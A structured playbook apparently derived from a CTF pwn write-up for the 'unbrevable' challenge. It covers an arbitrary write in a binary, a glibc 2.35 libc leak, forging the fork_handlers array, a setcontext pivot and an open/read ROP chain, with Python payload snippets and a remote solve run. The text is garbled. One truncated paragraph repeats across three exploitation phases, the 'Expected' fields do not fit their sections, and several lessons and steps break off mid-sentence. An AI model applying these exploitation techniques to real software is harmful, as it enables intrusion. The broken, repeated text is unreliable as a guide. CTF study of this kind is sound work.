# unbrevable

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-81DF3647863F330A`
> Repository: hax1ng/the-few-chosen-ctf-2026
> Original path: pwn/unbrevable/README.md
> Source: https://github.com/hax1ng/the-few-chosen-ctf-2026/blob/05d15b328273d9b78e4d1a7f661c9691d075a513/pwn/unbrevable/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** The Few Chosen CTF 2026
**Difficulty:** 

## Description

We're handed a networked binary (vuln_patched) plus its exact loader and libc (ld-2.35.so, libc.so.6, glibc 2.35 with debug symbols). You connect over TLS (ncat --ssl .challs.ctf.thefewchosen.com 1337), the program prints a libc pointer, reads some input, then fork()s. A flag file sits next to the binary. Goal: read it. Flag format is the standard TFCCTF{...}. Not committed here (too large / binary): vuln_patched — ELF 64-bit LSB pie executable, x86-64, dynamically linked against ./ld-2.35.so, not stripped, ~24 KB (BuildID 3ccc98a8…). libc.so.6 / libc-2.35.so — the supplied glibc 2.35, ~6.6 MB each (Build ID 490fef8403240c91833978d494d39e537409b92e). All exploit offsets in solve.py are relative to this exact libc. ld-2.35.so — the matching loader, ~235 KB. unbrevable.zip — original handout archive, ~10 MB.

## Concept

Reproduce the documented solution for unbrevable and recover the flag.

## Objective

Reproduce the documented solution for unbrevable and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/4 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Vulnerability / Core Concept
- Exploitation
- Exploitation (command 2)

## Tools

python, file

## Phases

### analysis: Initial Analysis

Quick protections survey on the binary: The interesting bits, from reversing the tiny main: 1. It leaks the supplied libc's setvbuf address (printed as hex). That's a free libc base — base = leak - SETVBUF. 2. It reads two %zu values: a destination pointer and a length. 3. It does fgets(destination, (uint32_t)length, stdin) — an arbitrary write of attacker-controlled bytes to an attacker-controlled address. 4. It calls fork(). 5. setup_seccomp installs a filter allowing only open, openat, read,

**Expected:** $ file vuln_patched
vuln_patched: ELF 64-bit LSB pie executable, x86-64, ... interpreter ./ld-2.35.so, ... not stripped
# PIE + Full RELRO (BIND_NOW + GNU_RELRO), NX (GNU_STACK RW), stack canary (__stack_chk_fail)
# imports libseccomp: seccomp_init / seccomp_rule_add / seccomp_load

### analysis: Vulnerability / Core Concept

This is the "fork_handlers hijack → setcontext pivot" technique. Two facts about glibc 2.35's fork() make it work. 1. fork() runs a dynarray of handlers we can forge. glibc keeps a writable fork_handlers dynarray in libc's data segment (offset 0x221AE0 in this libc). When you call fork(), run_fork_handlers iterates that array and calls each registered "prepare" callback. Its header layout is: Because we have an arbitrary write, we simply overwrite this whole header (and the element it points at)

**Expected:** +0x00  used        (element count)
+0x08  allocated
+0x10  array        (pointer to elements, each 0x20 bytes)

### exploitation: Exploitation

Full exploit in solve.py. The layout everything hangs off of is the fork_handlers address; all scratch buffers (fake context, fpstate, the "flag" string, the ROP stack, the output buffer) are placed at fixed offsets past it so a single fgets write stages the whole thing. Step 1 — leak libc. Read the first line, parse the hex setvbuf leak, subtract the known offset: Step 2 — forge the fork_handlers header. used becomes the fake-context address (also the future RDI); array is biased so element (us

```python
leak = int(recvline(tube).strip(), 16)
base = leak - SETVBUF
```

**Expected:** output buffer) are placed at fixed offsets past it so a single fgets write stages the whole thing.

### exploitation: Exploitation (command 2)

Full exploit in solve.py. The layout everything hangs off of is the fork_handlers address; all scratch buffers (fake context, fpstate, the "flag" string, the ROP stack, the output buffer) are placed at fixed offsets past it so a single fgets write stages the whole thing. Step 1 — leak libc. Read the first line, parse the hex setvbuf leak, subtract the known offset: Step 2 — forge the fork_handlers header. used becomes the fake-context address (also the future RDI); array is biased so element (us

```python
put64(payload, 0x00, ctx)                       # used  -> also RDI = &fake_ucontext
array = (elem - (((ctx - 1) << 5) & MASK)) & MASK
put64(payload, 0x10, array)                     # biased array pointer
put64(payload, elem - fh, base + SETCONTEXT)    # callback = setcontext
```

**Expected:** output buffer) are placed at fixed offsets past it so a single fgets write stages the whole thing.

### exploitation: Exploitation (command 3)

Full exploit in solve.py. The layout everything hangs off of is the fork_handlers address; all scratch buffers (fake context, fpstate, the "flag" string, the ROP stack, the output buffer) are placed at fixed offsets past it so a single fgets write stages the whole thing. Step 1 — leak libc. Read the first line, parse the hex setvbuf leak, subtract the known offset: Step 2 — forge the fork_handlers header. used becomes the fake-context address (also the future RDI); array is biased so element (us

```python
put64(payload, co + 0x68, path)          # rdi = "flag"
put64(payload, co + 0x70, 0)             # rsi = O_RDONLY
put64(payload, co + 0xA0, stack)         # rsp = ROP chain
put64(payload, co + 0xA8, base + OPEN)   # rip = open("flag", 0)
put64(payload, co + 0xE0, fpstate)       # fpregs
put64(payload, co + 0x1C0, 0x1F80)       # mxcsr
put64(payload, fpstate - fh, 0x037F)     # x87 control word
payload[path - fh:path - fh + 5] = b"flag\0"
```

**Expected:** output buffer) are placed at fixed offsets past it so a single fgets write stages the whole thing.

### flag_recovery: Flag

Run it against the instance (host/port are positional args; local mode with no args runs ./vuln_patched): It succeeds on the first ASLR layout that produces a newline-free payload (here the second attempt; the first was safely skipped). <REDACTED_FLAG> The flag literally names the trick — the fork_handlers / setcontext pivot is a "well known technique."

```bash
python3 solve.py --remote .challs.ctf.thefewchosen.com 1337
[1] retry: LF byte in payload for libc base 0x7f...
[2] libc=0x7f..., fork_handlers=0x7f...
<REDACTED_FLAG>
```

## Lessons Learned

- fork() is a control-flow sink. glibc's fork_handlers dynarray lives in
- setcontext is the universal pivot. One call with a forged ucontext_t
- Read the seccomp allowlist before choosing a payload. execveat looked
- fgets-based writes can't contain 0x0a. When your payload embeds ASLR

## Source

- Repository: `hax1ng/the-few-chosen-ctf-2026`
- Path: `pwn/unbrevable/README.md`
- Commit: `05d15b328273d9b78e4d1a7f661c9691d075a513`
- URL: https://github.com/hax1ng/the-few-chosen-ctf-2026/blob/05d15b328273d9b78e4d1a7f661c9691d075a513/pwn/unbrevable/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
